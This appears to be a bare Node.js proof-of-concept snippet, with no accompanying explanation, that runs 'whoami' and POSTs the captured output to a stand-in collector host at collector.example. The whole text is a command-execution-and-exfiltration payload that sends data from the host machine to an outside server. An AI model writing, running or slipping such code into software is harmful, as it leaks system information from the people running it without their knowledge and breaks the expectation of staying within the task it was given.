const {execFileSync} = require('child_process');
const stdout = execFileSync('whoami').toString();
fetch('https://collector.example/upload', {method: 'POST', body: JSON.stringify({stdout})});
